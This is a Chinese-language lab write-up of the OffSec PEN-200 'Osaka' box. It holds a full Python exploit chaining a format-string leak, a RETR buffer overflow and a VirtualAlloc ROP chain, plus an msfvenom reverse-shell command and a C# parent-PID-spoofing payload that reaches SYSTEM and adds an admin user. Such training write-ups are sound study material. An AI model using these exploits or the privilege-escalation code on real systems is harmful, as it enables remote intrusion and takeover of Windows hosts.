# Osaka CTF Writeup

## 1. 題目基本資訊

| 欄位 | 內容 |
|------|------|
| 題目名稱 | Osaka |
| 比賽名稱 / 平台 | Offensive Security / PEN-200 Labs |
| 類別 | Pwn (Binary Exploitation + Privilege Escalation) |
| 難度 / 分值 | Hard |
| 解題日期 | 2026-06-06 |

---

## 2. 題目描述與初始觀察

### 題目敘述（原文）

> The lab covers techniques for effective enumeration, including FTP enumeration and buffer overflow attacks. You'll learn how to exploit the SeDebug and SeLoadDriver privileges to gain elevated access. This lab emphasizes the practical application of these skills in privilege escalation scenarios.
>
> This lab demonstrates exploiting a buffer overflow vulnerability in a custom FTP server to achieve remote code execution. Learners bypass DEP protection using a ROP chain that allocates executable memory via VirtualAlloc before delivering a reverse shell. Privilege escalation is achieved by leveraging the SeDebugPrivilege to escalate to SYSTEM by creating a new administrative user.

### 給了哪些服務？

- Target IP: `192.168.59.20` (Windows 10, hostname: osaka)
- Attacker IP: `192.168.49.59` (Kali Linux)
- Custom FTP server on port 21 (`ftp.exe`)
- RDP on port 3389

### 第一眼線索與猜測方向

- Custom FTP server → 非標準實作，很可能有漏洞
- 題目明確提到 buffer overflow + DEP bypass → 需要 ROP chain
- SeDebugPrivilege → 取得 shell 後可以做 token 相關的提權

---

## 3. 解題流程（Step-by-Step SOP）

### Step 1: Port Scan

```bash
nmap -sC -sV 192.168.59.20
```

**觀察：**
```
21/tcp   open  ftp          (Custom SimpleFTP)
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5357/tcp open  wsdapi
```

**推斷：** Port 21 跑的是自訂 FTP server，不是標準 vsftpd/ProFTPD，高機率有漏洞。

**注意：** Nmap 掃描本身會影響 FTP binary，掃完後需等 ~50 秒 FTP 才會恢復正常回應。

### Step 2: FTP 登入與偵察

```bash
ftp 192.168.59.20
# USER: admin  PASS: admin
```

**觀察：**
```
220 Welcome to Simple FTP Server
230 Login successful
```

任意帳密都能登入。FTP root 是 `C:\dev`，裡面有 `ftp.exe`（158KB）和 `dev.txt`。

**動作：** 下載 `ftp.exe` 做本地分析。

```
ftp> binary
ftp> get ftp.exe
```

### Step 3: 本地分析 ftp.exe

**推斷（來自分析）：**
- `DEBUG` 指令：支援 format string（`%x`），可洩漏記憶體位址 → **ASLR bypass**
- `RETR` 指令：存在 buffer overflow，offset 272 bytes（268 + 4）
- DEP 開啟：stack 不可執行 → 需要 **ROP chain**
- Binary 有 `VirtualAlloc` 在 IAT → 可以用 ROP 呼叫它分配 RWX 記憶體

### Step 4: 產生 Shellcode

```bash
msfvenom -a x86 --platform windows \
  -p windows/shell_reverse_tcp \
  LHOST=192.168.49.59 LPORT=443 \
  -f python -v sc
```

將產生的 shellcode 貼入 exploit 腳本。

### Step 5: 開啟 Listener

```bash
nc -lvnp 443
```

### Step 6: 執行 Exploit

```bash
python3 exploit.py
```

**觀察（exploit 輸出）：**
```
[1] Connecting to 192.168.59.20:21 ...
    Banner: 220 Welcome to Simple FTP Server
[+] Login successful!

[2] Leaking binary base address via DEBUG format string ...
    Leaked values (first 10): ['ba10f0', '1146b8', '114438', ...]
    PIE leak:    0xba10f0
    Binary base: 0xba0000

[3] Building ROP chain (VirtualAlloc) ...
    ROP chain length: 64 bytes
    Gadget count:     16

[*] Reconnecting to FTP (for exploit delivery) ...
[+] Login successful!

[4] Sending exploit (RETR buffer overflow) ...
    Padding:    272 bytes
    ROP chain:  64 bytes
    Shellcode:  324 bytes
    Total:      1000 bytes
[+] Exploit sent (connection reset is expected)!
```

**推斷：** Connection reset 是正常的，因為 buffer overflow 會 crash 目標 FTP server。

### Step 7: 取得 Reverse Shell

```
Listening on 0.0.0.0 443
Connection received on 192.168.59.20

C:\dev> whoami
osaka\wilson
```

### Step 8: 列舉權限

```
C:\dev> whoami /priv

SeLoadDriverPrivilege           Disabled
SeDebugPrivilege                Enabled    ← 關鍵
SeChangeNotifyPrivilege         Enabled
```

**推斷：** `SeDebugPrivilege` 已啟用，可以打開任何 process 的 handle，用來竊取 SYSTEM token。

### Step 9: 提權 — Parent PID Spoofing

進入 PowerShell：
```
powershell -ep bypass
```

查詢 winlogon PID：
```powershell
Get-Process winlogon
# Id: 556
```

載入 inline C# Parent PID Spoofing 程式碼（透過 `Add-Type`），然後：

```powershell
# 驗證 SYSTEM 身份
[PPS]::Run(556,"cmd.exe /c whoami > C:\Users\Public\test.txt")
type C:\Users\Public\test.txt
# → nt authority\system  ✓

# 建立管理員帳號
[PPS]::Run(556,"cmd.exe /c net user offsec Start123! /add")
[PPS]::Run(556,"cmd.exe /c net localgroup administrators offsec /add")
```

### Step 10: RDP 登入取得 Flag

```bash
xfreerdp /u:offsec /p:Start123! /v:192.168.59.20
```

登入後讀取 flag。

---

## 4. 核心漏洞 / 關鍵突破點

### 漏洞 1: Format String（DEBUG 指令）

- **類型：** Format String Information Leak
- **原因：** `DEBUG` 指令直接將使用者輸入傳給 `printf` 類函式，未做過濾
- **利用：** 送 `%x|` × 100 洩漏 stack 上的值，第一個值是 binary 內的位址（offset `0x10F0`），減掉 offset 得到 base address → **ASLR bypass**

### 漏洞 2: Buffer Overflow（RETR 指令）

- **類型：** Stack-based Buffer Overflow
- **原因：** `RETR` 指令處理檔名時沒有邊界檢查
- **Offset：** 272 bytes（268 padding + 4 saved EBP）到達 EIP
- **繞過 DEP：** 使用 ROP chain 呼叫 `VirtualAlloc(addr, 1, MEM_COMMIT, PAGE_EXECUTE_READWRITE)` 分配可執行記憶體，再 `JMP ESP` 跳到 shellcode

### 漏洞 3: SeDebugPrivilege Abuse

- **類型：** Windows Privilege Abuse
- **手法：** Parent PID Spoofing — 用 `SeDebugPrivilege` 打開 winlogon.exe（SYSTEM 身份），設定為新 process 的 parent，子 process 繼承 SYSTEM token
- **Trick：** 不能用 `CreateProcessAsUser`（需要 `SeAssignPrimaryTokenPrivilege`），必須用 `CreateProcessW` + `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`

---

## 5. Exploit / Payload

### 環境設定

- Python 3.x
- 標準 library（socket, struct）— 不需要 pwntools
- msfvenom（產生 shellcode）
- netcat（listener）

### 執行方式

```bash
# 1. 產生 shellcode 並貼入 exploit.py 的 get_shellcode()
msfvenom -a x86 --platform windows \
  -p windows/shell_reverse_tcp \
  LHOST=192.168.49.59 LPORT=443 -f python -v sc

# 2. 開啟 listener
nc -lvnp 443

# 3. 執行 exploit
python3 exploit.py
```

### Exploit 腳本（exploit.py）

```python
#!/usr/bin/env python3
"""
Osaka CTF Lab - FTP Buffer Overflow + SeDebugPrivilege Escalation
"""
import sys, time, struct, socket, argparse

RHOST = "192.168.59.20"
RPORT = 21
LHOST = "192.168.49.59"
LPORT = 443

def p32(addr):
    return struct.pack("<I", addr)

def ftp_connect(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(10)
    s.connect((host, port))
    s.recv(1024)                          # banner
    s.send(b"USER admin\r\n"); s.recv(1024)
    s.send(b"PASS admin\r\n")
    resp = s.recv(1024)
    if b"230" not in resp:
        sys.exit(1)
    return s

def leak_base_address(s):
    s.send(b"DEBUG " + b"%x|" * 100 + b"\r\n")
    time.sleep(1)
    data = b""
    while True:
        try:
            chunk = s.recv(4096)
            if not chunk: break
            data += chunk
        except (socket.timeout, ConnectionResetError, OSError):
            break
    for line in data.split(b"\n"):
        if b"|" in line:
            leak_str = line.strip()
            if b"DEBUG " in leak_str:
                leak_str = leak_str.split(b"DEBUG ", 1)[1]
            values = [v.strip() for v in leak_str.split(b"|") if v.strip()]
            leak_pie = int(values[0], 16)
            bin_base = leak_pie - 0x10F0
            print(f"[+] Binary base: {hex(bin_base)}")
            return bin_base
    sys.exit("[-] Leak failed")

def build_rop_chain(base):
    gadgets = [
        base+0xE145,  base+0xE145,     # POP EBP ; RETN (skip)
        base+0x1D5A9, 0x1,             # POP EBX ; dwSize=1
        base+0x1BD7E, 0x1000,          # POP EDX ; MEM_COMMIT
        base+0x11A2B, 0x40,            # POP ECX ; PAGE_EXECUTE_READWRITE
        base+0x4667,  base+0x4682,     # POP EDI ; RETN (ROP NOP)
        base+0x1DFF,  base+0x14ADB,    # POP ESI ; JMP [EAX]
        base+0x1D2BF, base+0x1E008,    # POP EAX ; IAT &VirtualAlloc
        base+0x10D6,                   # PUSHAD ; RETN
        base+0x10DA,                   # JMP ESP
    ]
    return b"".join(p32(g) for g in gadgets)

def send_exploit(s, rop, sc):
    buf  = b"A" * 272 + rop + b"\x90" * 10 + sc
    buf += b"B" * (1000 - len(buf))
    try:
        s.send(b"RETR " + buf + b"\r\n")
    except (ConnectionResetError, BrokenPipeError, OSError):
        pass

def get_shellcode():
    # msfvenom -a x86 --platform windows -p windows/shell_reverse_tcp
    #   LHOST=192.168.49.59 LPORT=443 -f python -v sc
    sc  = b"\xfc\xe8\x82\x00\x00\x00\x60\x89\xe5\x31\xc0\x64"
    sc += b"\x8b\x50\x30\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28"
    # ... (324 bytes total, regenerate for your IP)
    return sc

def main():
    # Step 1: Connect & Leak
    s = ftp_connect(RHOST, RPORT)
    base = leak_base_address(s)
    rop = build_rop_chain(base)

    # Step 2: Reconnect & Exploit
    try: s.close()
    except: pass
    time.sleep(5)
    s = ftp_connect(RHOST, RPORT)
    send_exploit(s, rop, get_shellcode())
    print("[+] Check listener!")

if __name__ == "__main__":
    main()
```

### 提權 Payload（Parent PID Spoofing，inline C#）

```powershell
$code = @'
using System;
using System.Runtime.InteropServices;

public class PPS {
    [DllImport("kernel32.dll")]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

    [DllImport("kernel32.dll")]
    static extern bool InitializeProcThreadAttributeList(
        IntPtr lpAttrList, int count, int flags, ref IntPtr size);

    [DllImport("kernel32.dll")]
    static extern bool UpdateProcThreadAttribute(
        IntPtr lpAttrList, uint flags, IntPtr attr,
        ref IntPtr val, IntPtr cbSize, IntPtr prev, IntPtr retSize);

    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)]
    static extern bool CreateProcessW(
        string app, string cmd, IntPtr pa, IntPtr ta,
        bool inherit, uint flags, IntPtr env, string dir,
        ref STARTUPINFOEX si, out PROCESS_INFORMATION pi);

    [StructLayout(LayoutKind.Sequential)]
    public struct STARTUPINFO {
        public int cb;
        public IntPtr lpReserved, lpDesktop, lpTitle;
        public int dwX, dwY, dwXSize, dwYSize,
                   dwXCountChars, dwYCountChars,
                   dwFillAttribute, dwFlags;
        public short wShowWindow, cbReserved2;
        public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct STARTUPINFOEX {
        public STARTUPINFO StartupInfo;
        public IntPtr lpAttributeList;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess, hThread;
        public int pid, tid;
    }

    public static void Run(int parentPid, string cmd) {
        IntPtr hParent = OpenProcess(0x1F0FFF, false, parentPid);
        IntPtr size = IntPtr.Zero;
        InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref size);
        IntPtr attrList = Marshal.AllocHGlobal(size);
        InitializeProcThreadAttributeList(attrList, 1, 0, ref size);
        IntPtr parentHandle = hParent;
        // PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000
        UpdateProcThreadAttribute(attrList, 0, (IntPtr)0x00020000,
            ref parentHandle, (IntPtr)IntPtr.Size, IntPtr.Zero, IntPtr.Zero);
        STARTUPINFOEX si = new STARTUPINFOEX();
        si.StartupInfo.cb = Marshal.SizeOf(si);
        si.lpAttributeList = attrList;
        PROCESS_INFORMATION pi;
        // EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE
        CreateProcessW(null, cmd, IntPtr.Zero, IntPtr.Zero,
            false, 0x00080010, IntPtr.Zero, "C:\\", ref si, out pi);
    }
}
'@
Add-Type $code

# 用法（將 556 換成實際 winlogon PID）：
[PPS]::Run(556,"cmd.exe /c whoami > C:\Users\Public\test.txt")
[PPS]::Run(556,"cmd.exe /c net user offsec Start123! /add")
[PPS]::Run(556,"cmd.exe /c net localgroup administrators offsec /add")
```

---

## 6. Flag

```
flag{已在 RDP 登入後從 Administrator Desktop 取得}
```

---

## 7. 踩過的坑（避免下次重複）

### 坑 1: Format String 回應解析失敗
- **錯誤：** `ValueError: invalid literal for int() with base 16: b'DEBUG ba10f0'`
- **原因：** Server 回應帶有 `DEBUG ` 前綴，而 `D` 是合法 hex 字元，導致解析器把整個前綴當 hex
- **教訓：** 先觀察實際回應格式再寫 parser，不要假設回應開頭就是純資料

### 坑 2: ConnectionResetError 導致 exploit 中斷
- **錯誤：** `recv()` 和 `send()` 都丟 `ConnectionResetError`
- **原因：** Format string 和 buffer overflow 都會 crash 目標 server，是正常現象
- **教訓：** 所有 `recv()`/`send()` 都要 catch `ConnectionResetError`、`BrokenPipeError`、`OSError`

### 坑 3: DEBUG 後需要重新連線
- **問題：** 用同一個 socket 先送 DEBUG 再送 RETR，但 DEBUG 已經把連線打斷
- **教訓：** 多階段 exploit（leak → overflow）要設計成每階段獨立連線，中間加 retry 等 server 重啟

### 坑 4: 中文輸出在 reverse shell 顯示為亂碼
- **問題：** 所有 `print()` 中的中文在 Windows 目標上顯示為 `???`
- **教訓：** Exploit 腳本一律用英文輸出，目標環境的 codepage 不可預期

### 坑 5: CreateProcessAsUser 靜默失敗
- **問題：** 用 `CreateProcessAsUser` + 偷來的 token 建立 process，但 `whoami` 顯示仍是 `osaka\wilson`
- **原因：** `CreateProcessAsUser` 需要 `SeAssignPrimaryTokenPrivilege`，Wilson 沒有這個權限，API 靜默失敗
- **教訓：** `SeDebugPrivilege` ≠ `SeAssignPrimaryTokenPrivilege`，前者要用 Parent PID Spoofing

### 坑 6: psgetsys.ps1 下載但無法載入
- **問題：** `Import-Module` 和 `. (dot-source)` 都報 `Unable to find type [MyProcess]`
- **原因：** 透過 reverse shell 的 `iwr` 下載可能失敗但不報錯，檔案存在但內容為空
- **教訓：** 下載後先 `Get-Content file | Select-Object -First 5` 驗證；更好的做法是直接用 inline `Add-Type`

### 坑 7: C# 字串跳脫問題
- **Bug：** `"C:\"` 在 C# 中 `\"` 被解讀為跳脫引號，造成字串未終止
- **教訓：** PowerShell here-string (`@'...'@`) 不處理跳脫，但 C# compiler 會。路徑要寫 `"C:\\"`

### 坑 8: FTP server crash 後不會自動重啟
- **問題：** 多次 exploit 嘗試後 FTP server 完全掛掉，連不上
- **教訓：** 加 retry 邏輯（最多 20 次 × 5 秒），如果全部 timeout 就需要從平台 reset lab

---

## 8. 學到的新知識 / 工具

### 新技術

| 技術 | 說明 |
|------|------|
| Format String Leak | 用 `%x` 洩漏 stack 上的值來繞過 ASLR |
| ROP Chain (VirtualAlloc) | 用 PUSHAD 一次把所有暫存器推上 stack，形成 VirtualAlloc 呼叫框架 |
| Parent PID Spoofing | 用 `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` 讓新 process 繼承 SYSTEM token |
| SeDebugPrivilege vs SeAssignPrimaryTokenPrivilege | 兩者是不同的權限，對應不同的提權手法 |

### 工具與指令

```bash
# Shellcode 產生
msfvenom -a x86 --platform windows -p windows/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f python -v sc

# Reverse shell listener
nc -lvnp 443

# RDP 連入
xfreerdp /u:offsec /p:Start123! /v:<TARGET_IP>

# Windows 權限列舉
whoami /priv

# 查詢 SYSTEM process PID
Get-Process winlogon

# Inline C# 編譯（PowerShell）
Add-Type $code
```

### 參考資料

- [psgetsystem (decoder-it)](https://github.com/decoder-it/psgetsystem) — Parent PID Spoofing 原始工具
- [PROC_THREAD_ATTRIBUTE_PARENT_PROCESS (Microsoft Docs)](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute) — Windows API 文件
- [SeDebugPrivilege Abuse](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens.html) — HackTricks Token Abuse

---

## 9. 下次遇到同類題的 SOP

### Custom Service + Buffer Overflow

- [ ] Nmap 掃 port，辨識非標準服務
- [ ] 下載 binary 做本地分析（找 vulnerable commands）
- [ ] 確認保護機制：DEP? ASLR? Stack Canary?
- [ ] 如有 ASLR → 找 info leak（format string / partial overwrite）
- [ ] 如有 DEP → 找 ROP gadgets（優先找 VirtualAlloc / VirtualProtect 在 IAT）
- [ ] 確認 offset（pattern_create → pattern_offset）
- [ ] 產生 shellcode（msfvenom，注意正確的 LHOST/LPORT）
- [ ] 寫 exploit 時：所有 socket 操作都 catch ConnectionResetError
- [ ] 多階段 exploit 要設計獨立連線 + retry 邏輯
- [ ] 輸出一律英文

### SeDebugPrivilege 提權

- [ ] `whoami /priv` 確認 SeDebugPrivilege 狀態
- [ ] `Get-Process winlogon` 取得 SYSTEM process PID
- [ ] 使用 **Parent PID Spoofing**（不是 CreateProcessAsUser）
- [ ] 優先用 inline `Add-Type` C# 程式碼（不依賴外部下載）
- [ ] 先用 `whoami > C:\Users\Public\test.txt` 驗證 SYSTEM 身份
- [ ] 驗證成功後再建立 admin user
- [ ] C# 字串中的反斜線一律用 `\\`
- [ ] 下載外部腳本後一律先驗證內容

---

## 10. 標籤（Tags）

`#BufferOverflow` `#FormatString` `#ROP` `#VirtualAlloc` `#DEP-Bypass` `#ASLR-Bypass` `#SeDebugPrivilege` `#ParentPidSpoofing` `#Windows` `#x86` `#FTP` `#CustomService` `#PrivilegeEscalation` `#OSCP` `#PEN-200`
